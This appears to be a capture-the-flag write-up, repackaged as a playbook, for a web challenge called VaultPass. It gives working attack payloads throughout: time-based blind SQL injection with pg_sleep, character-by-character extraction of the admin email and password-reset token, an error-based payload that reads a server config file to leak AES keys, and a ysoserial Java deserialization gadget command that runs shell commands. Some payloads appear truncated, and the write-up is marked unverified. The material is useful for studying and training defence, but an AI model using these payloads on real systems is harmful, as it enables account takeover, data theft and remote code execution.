# VaultPass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1E487A80FF1BFC47`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: web/vaultpass/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/vaultpass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

VaultPass is an enterprise password manager used internally at ChConf. The dev team recently shipped a vault backup import feature. A security review flagged it as high risk, but it shipped anyway because "the encryption protects it." The source code of the import module has been leaked. The flag is on the server. Target: http://:8888

## Concept

POST /import/passwords decrypts the submitted base64 blob with the AES key/IV from /web.ini, then passes the decrypted bytes directly to ObjectInputStream.readObject() with no class filter: commons-collections 3.1 is on the classpath. The CommonsCollections6 gadget chain from ysoserial works on any JVM version.

## Objective

Reproduce the documented solution for VaultPass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Finding the injection point
- Finding the injection point (command 2)
- Extracting the admin email

## Tools

curl, python, file, pycryptodome

## Phases

### recon: Reconnaissance

Browsing the application reveals four sections after login: All authenticated pages redirect to /login without a session. There is no registration endpoint. The import page documents the backup format openly: And notes that the decryption key is stored in the system configuration. This is the clearest hint toward the intended chain.

**Expected:** 1. Serialize the vault record list as a Java object
2. Encrypt with AES/CBC/PKCS5Padding
3. Base64-encode the ciphertext

### exploitation: Finding the injection point

The forgot-password form (POST /forgot-password, parameter email) is publicly accessible. Submitting a normal email always returns the same generic message regardless of whether the address exists, so the response body is useless as an oracle. However, submitting a payload that calls pg_sleep() reveals that the server-side query executes the injected SQL before returning: Response time jumps from ~30 ms to ~3 seconds. Confirmed blind SQLi. Note: The simpler form ' AND pg_sleep(3)-- does not work

Documented artifact:
email=x' OR (SELECT 1 FROM pg_sleep(3)) IS NOT NULL--

**Expected:** returns the same generic message regardless of whether the address exists, so the response body is useless as an oracle.

### exploitation: Finding the injection point (command 2)

The forgot-password form (POST /forgot-password, parameter email) is publicly accessible. Submitting a normal email always returns the same generic message regardless of whether the address exists, so the response body is useless as an oracle. However, submitting a payload that calls pg_sleep() reveals that the server-side query executes the injected SQL before returning: Response time jumps from ~30 ms to ~3 seconds. Confirmed blind SQLi. Note: The simpler form ' AND pg_sleep(3)-- does not work

Documented artifact:
-- TRUE  → sleeps
x' OR (SELECT CASE WHEN () THEN pg_sleep(3) ELSE pg_sleep(0) END) IS NOT NULL--

-- FALSE → returns immediately

**Expected:** returns the same generic message regardless of whether the address exists, so the response body is useless as an oracle.

### exfiltration: Extracting the admin email

The vulnerable query is approximately: Extract the admin email character by character using SUBSTRING: Use a binary-search approach over printable ASCII to find each character efficiently. The full extraction script is at the bottom of this writeup. Result: aziz@chconf.uz

Documented artifact:
SELECT id FROM users WHERE email = ''

### exfiltration: Extracting the admin email (command 2)

The vulnerable query is approximately: Extract the admin email character by character using SUBSTRING: Use a binary-search approach over printable ASCII to find each character efficiently. The full extraction script is at the bottom of this writeup. Result: aziz@chconf.uz

Documented artifact:
x' OR (SELECT CASE WHEN
  SUBSTRING((SELECT email FROM users WHERE is_admin=true LIMIT 1), , 1) = ''
  THEN pg_sleep(3) ELSE pg_sleep(0) END) IS NOT NULL--

### analysis: Triggering a reset token

Submit the real admin email to generate a token: The server creates a 64-character hex token in the tokens table (valid for 2 hours).

```bash
curl -s -X POST http://TARGET/forgot-password \
  --data-urlencode "email=aziz@chconf.uz"
```

### exfiltration: Extracting the token

Extract the token the same way, reading from the tokens table: Tokens are hex ([0-9a-f]), so only 16 candidates per character — fast to enumerate.

Documented artifact:
x' OR (SELECT CASE WHEN
  SUBSTRING((SELECT token FROM tokens
             JOIN users ON tokens.user_id = users.id
             WHERE users.is_admin=true
             ORDER BY tokens.created_at DESC LIMIT 1), , 1) = ''
  THEN pg_sleep(3) ELSE pg_sleep(0) END) IS NOT NULL--

### analysis: The payload

The || (string concatenation) operator forces PostgreSQL to evaluate the CAST expression before the UPDATE can proceed. When the CAST from text to integer fails, PostgreSQL includes the full text value in the error message. pg_read_file('/web.ini') is blocked by the WAF. pg_read_binary_file('/web.ini') is not — and wrapping it in convert_from(..., 'UTF8') converts the raw bytes to text, making CAST possible.

**Expected:** ' || CAST(convert_from(pg_read_binary_file('/web.ini'),'UTF8') AS INTEGER)--

**Fallback:** When the CAST from text to integer fails, PostgreSQL includes the full text value in the error message.

### analysis: The leak

The error response contains: The values are base64-encoded. Decode them:

Documented artifact:
Ma'lumotlar bazasi xatosi: ... ERROR: invalid input syntax for type integer:
"[vaultpass]
key=VjRhdWx0UGFzc0tleTEyMw==
iv=VjR1bHRJVjEyMzQ1Njc4IQ==
"

### analysis: The leak (command 2)

The error response contains: The values are base64-encoded. Decode them:

```python
from base64 import b64decode
key = b64decode("VjRhdWx0UGFzc0tleTEyMw==")  # → b'V4aultPassKey123'
iv  = b64decode("VjR1bHRJVjEyMzQ1Njc4IQ==")  # → b'V4ultIV12345678!'
```

### analysis: The vulnerability

POST /import/passwords decrypts the submitted base64 blob with the AES key/IV from /web.ini, then passes the decrypted bytes directly to ObjectInputStream.readObject() with no class filter: commons-collections 3.1 is on the classpath. The CommonsCollections6 gadget chain from ysoserial works on any JVM version.

```java
ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(decrypted));
Object imported = ois.readObject();
```

### analysis: Step 3a — Generate the ysoserial payload

Important: The app container runs Alpine Linux with BusyBox sh. Shell operators like >, |, ; are not interpreted when passed as a single string to Runtime.exec() — Java splits on whitespace and executes directly without a shell. Use /bin/sh -c explicitly: /bin/sh -c "ls / > /vaultpass_uploads/ls.txt" Or use simple commands that need no shell (cp, cat, etc.).

```bash
java \
  --add-opens java.base/java.util=ALL-UNNAMED \
  --add-opens java.base/java.lang.reflect=ALL-UNNAMED \
  --add-opens java.base/java.lang=ALL-UNNAMED \
  -jar ysoserial-all.jar CommonsCollections6 \
  "ls / > /vaultpass_uploads/ls.txt" \
payload.bin
```

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `web/vaultpass/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/web/vaultpass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
